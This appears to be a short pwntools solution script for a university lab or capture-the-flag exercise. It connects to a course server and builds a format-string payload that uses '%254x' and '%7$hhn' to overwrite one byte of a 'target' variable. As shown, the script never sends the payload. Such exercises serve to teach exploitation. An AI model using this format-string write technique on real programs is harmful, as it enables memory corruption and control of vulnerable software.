from urllib import response
from pwn import *

SERVER = "mustard.stt.rnl.tecnico.ulisboa.pt"
PORT = 25195

s = remote(SERVER, PORT, timeout=9999)

elf = ELF("05_write_specific_byte")
target_address = elf.symbols["target"]
msb_target_address = target_address + 3 # most significant byte address

payload = p32(msb_target_address) 
payload += b"%254x"  # to write 254 bytes
payload += b"%7$hhn" # write to the address in the 7th argument 

s.recvline() # skip prints
s.recvline()

r = s.recvline() 
print(r.decode())